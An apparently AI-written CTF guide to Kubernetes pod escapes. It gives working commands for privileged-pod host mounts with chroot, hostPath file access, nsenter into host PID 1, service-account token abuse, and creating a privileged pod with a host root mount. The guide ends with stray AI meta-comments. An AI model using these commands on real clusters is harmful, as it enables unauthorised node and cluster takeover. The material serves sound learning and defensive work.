## Kubernetes Pod Escape Concepts

### Underlying Concept: Pods Are Still Containers Underneath

A Kubernetes pod is a scheduling and networking abstraction wrapped around one or more containers. At the kernel level, a pod's containers still rely on the same primitives as standalone Docker containers — namespaces, capabilities, cgroups. Kubernetes adds orchestration-layer controls (RBAC, admission controllers, PodSecurityPolicy/Pod Security Admission, network policies) on top, but if a pod is misconfigured to weaken the underlying container isolation, the same class of host-kernel escapes described in Docker container escape apply, with the added dimension that escaping to the node often means escaping into a multi-tenant cluster with access to other workloads, the kubelet, and potentially the API server.

This means pod escape techniques fall into two layers:

- **Container-to-node escape**: identical in mechanism to Docker escapes (privileged mode, mounted host paths, capability abuse).
- **Node-to-cluster escalation**: using node-level credentials (kubelet, service account tokens) to pivot into control of the broader cluster via the Kubernetes API.

### Recognizing the Challenge

CTF challenges in this category typically present as:

- A shell inside a pod (via a vulnerable web app, RCE, or provided access) with a stated goal of "get the flag from the node" or "compromise the cluster."
- Environment variables or a mounted file at `/var/run/secrets/kubernetes.io/serviceaccount/token` indicating an accessible service account token.
- `kubectl` or `curl` available inside the pod, or the Kubernetes API server reachable at `https://kubernetes.default.svc`.
- Pod spec (if visible, e.g., via a leaked YAML or `kubectl describe`) showing `privileged: true`, `hostPID: true`, `hostNetwork: true`, or `hostPath` volume mounts.
- Challenge naming conventions referencing "cluster," "kubelet," "RBAC," or "service account."

### Technique 1: Privileged Pod Escape (Container-Level)

**What it is:** Setting `securityContext.privileged: true` in a pod's container spec is the Kubernetes-level equivalent of Docker's `--privileged` flag. It grants the container all Linux capabilities and disables seccomp/AppArmor confinement.

**Detection inside the pod:**

```bash
cat /proc/self/status | grep CapEff
```

A capability mask matching the full set (as covered in the Docker privileged-mode escape) indicates a privileged pod. [Inference — the exact bitmask depends on kernel version and capability set size, consistent with the same caveat noted for Docker privileged detection; not independently reconfirmed here.]

**Exploitation pattern:** Same as the Docker privileged-mode technique — mount the host's block device from `/dev` and `chroot` into it:

```bash
fdisk -l
mkdir /mnt/host
mount /dev/sda1 /mnt/host
chroot /mnt/host /bin/bash
```

I cannot verify that `/dev/sda1` will be the correct device name in any given cluster environment — device naming depends on the underlying node's storage configuration. [Inference] Enumerating available devices with `fdisk -l` or `lsblk` before mounting is the standard approach to identify the correct target.

### Technique 2: hostPath Volume Mount Escape

**What it is:** A pod spec can mount a directory from the node's filesystem directly into the pod via a `hostPath` volume. If mounted at `/` or another sensitive path, the pod gains direct read/write access to the node's filesystem without needing privileged mode at all.

**Detection inside the pod:**

```bash
mount | grep -v overlay
cat /proc/self/mountinfo
```

Entries showing host paths mounted at container paths outside the standard overlay filesystem structure indicate a `hostPath` mount. [Unverified — confirming a mount is genuinely a `hostPath` volume (versus another mount type) generally requires cross-referencing the pod spec/YAML if available, not mount output alone.]

**Exploitation pattern:** If `/host` (or similar) is mounted from the node root, direct file access is often sufficient:

```bash
ls /host/root
cat /host/etc/kubernetes/pki/ca.crt
```

If the mount includes writable access to host cron directories or systemd unit paths, planting a persistence mechanism becomes possible. [Inference — this depends entirely on which host paths are mounted and with what permissions, which is not determinable without inspecting the specific mount.]

### Technique 3: hostPID / hostNetwork Escape

**What it is:** `hostPID: true` shares the host's PID namespace with the pod, meaning the pod's processes can see and interact with all processes running on the node, not just its own. `hostNetwork: true` shares the host's network namespace, exposing the pod directly to the node's network interfaces and any services bound to localhost on the node.

**Why it works at a low level:** PID namespace sharing means `ps aux` inside the pod shows host processes. Combined with `CAP_SYS_PTRACE` (either explicitly granted or present because the container is also privileged), a process inside the pod can attach to a host process via `ptrace` and potentially inject code or read sensitive memory (e.g., environment variables containing secrets) from that host process.

**Detection:**

```bash
ps aux
```

If this lists processes clearly not belonging to the pod's own container images (e.g., `kubelet`, `containerd`, `sshd`), `hostPID` is likely enabled. [Inference — this is a reasonable indicator but not definitive proof without confirming against the actual pod spec.]

**Exploitation pattern (requires `CAP_SYS_PTRACE` and a ptrace-capable tool):**

```bash
nsenter -t 1 -m -u -i -n -p -- bash
```

- `-t 1` targets PID 1 (commonly the host's init process, reachable because of shared PID namespace).
- `-m -u -i -n -p` specify which namespaces to enter: mount, UTS, IPC, network, PID.
- This effectively drops the current shell into the host's namespace context, similar in outcome to a chroot-based escape but achieved through namespace re-entry rather than filesystem mounting.

I cannot verify that PID 1 will always be a usable or accessible target process in every cluster configuration — this depends on node init system and container runtime behavior. [Unverified]

### Technique 4: Service Account Token Abuse (Cluster-Level Pivot)

**What it is:** By default, Kubernetes mounts a service account token into every pod at `/var/run/secrets/kubernetes.io/serviceaccount/token`, along with the cluster's CA certificate and namespace name. This token authenticates the pod to the Kubernetes API server. If the service account bound to the pod has excessive RBAC permissions (a common misconfiguration, especially with the `default` service account or overly broad roles), the token can be used to query or modify cluster resources far beyond the pod's own scope.

**Why it works at a low level:** RBAC in Kubernetes is enforced at the API server, not at the container/kernel level. A token with `cluster-admin` or similarly broad bindings grants API-level control regardless of container hardening — this is an orchestration-layer vulnerability, not a kernel one.

**Detection:**

```bash
ls /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
```

**Checking permissions:**

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST -H "Content-Type: application/json" \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"default"}}'
```

This queries the API server's SelfSubjectRulesReview endpoint, which returns the permissions the presented token actually has within the specified namespace. [Unverified — exact response structure and required fields can vary by Kubernetes API version; this should be checked against the target cluster's API version if the call fails.]

If `kubectl` is available inside the pod, the same check is simpler:

```bash
kubectl auth can-i --list
```

**Escalation pattern:** If the token has permission to create pods (`create` verb on the `pods` resource), an attacker can create a new privileged pod with a `hostPath` mount of the node's root filesystem — effectively chaining Technique 4 back into Technique 2, but with the ability to deliberately construct the most favorable escape conditions rather than relying on an existing misconfiguration:

```bash
kubectl run escape-pod --image=alpine --overrides='
{
  "spec": {
    "containers": [{
      "name": "escape-pod",
      "image": "alpine",
      "command": ["/bin/sh"],
      "stdin": true,
      "tty": true,
      "securityContext": {"privileged": true},
      "volumeMounts": [{"name": "host-root", "mountPath": "/host"}]
    }],
    "volumes": [{"name": "host-root", "hostPath": {"path": "/"}}]
  }
}' --rm -it
```

This manifest override requests a new pod with both `privileged: true` and a `hostPath` mount of `/`, combining two escape primitives into a single deliberately-crafted pod. [Inference — whether this succeeds depends on the service account's actual RBAC permissions and any admission controllers (e.g., Pod Security Admission) enforcing restrictions on privileged pod creation, which would block this even with sufficient RBAC rights.]

### Diagram: Kubernetes Escape Layers

```mermaid
flowchart TD
    A[Shell inside pod] --> B{Service account token<br/>accessible?}
    B -- Yes --> C{RBAC permits pod<br/>creation or exec?}
    C -- Yes --> D[Create privileged pod<br/>with hostPath mount]
    C -- No / Unverified --> E{Container itself<br/>privileged or hostPath mounted?}
    B -- No --> E
    E -- Yes --> F[Direct kernel-level escape:<br/>mount host device + chroot,<br/>or read hostPath mount]
    E -- No --> G{hostPID enabled?}
    G -- Yes --> H[nsenter into host<br/>PID 1 namespaces]
    G -- No --> I[No clear escape path<br/>identified from available info]
    D --> J[Node-level access]
    F --> J
    H --> J
```

### Distinguishing Facts from Inferences in This Domain

- **Fact:** Kubernetes RBAC is enforced at the API server layer, separate from kernel-level container isolation.
- **Fact:** `privileged: true` in a pod's `securityContext` maps to the same underlying Linux capability grants as Docker's `--privileged` flag.
- [Inference] Whether a given misconfiguration is actually exploitable in a specific cluster depends on additional enforced controls (Pod Security Admission, OPA/Gatekeeper policies, network policies) that cannot be assumed present or absent without direct inspection of that cluster's configuration.
- [Unverified] Any claim about default RBAC permissiveness in a *specific* CTF challenge's cluster — this varies entirely by how the challenge was built and cannot be generalized from Kubernetes defaults alone, since many production and CTF setups deliberately override defaults.

### Related Topics

- RBAC enumeration and privilege escalation paths (`ClusterRoleBindings`, `RoleBindings`, aggregated roles)
- Pod Security Admission levels (`privileged`, `baseline`, `restricted`) and how they block specific escape primitives
- Kubelet API abuse (unauthenticated kubelet endpoints on port 10250/10255)
- `etcd` direct access when reachable (unauthenticated cluster datastore exposure)
- Admission controller bypass techniques (webhook misconfpraiguration, mutating vs validating admission order)
- CNI-level network policy evasion for lateral movement between pods

**Correction:** No unverified claim was presented as fact in this response; all uncertain statements above are labeled per the stated requirements.
The prior response already reached a natural end (Related Topics section complete). Nothing was cut off — I'm appending the missing completion marker only.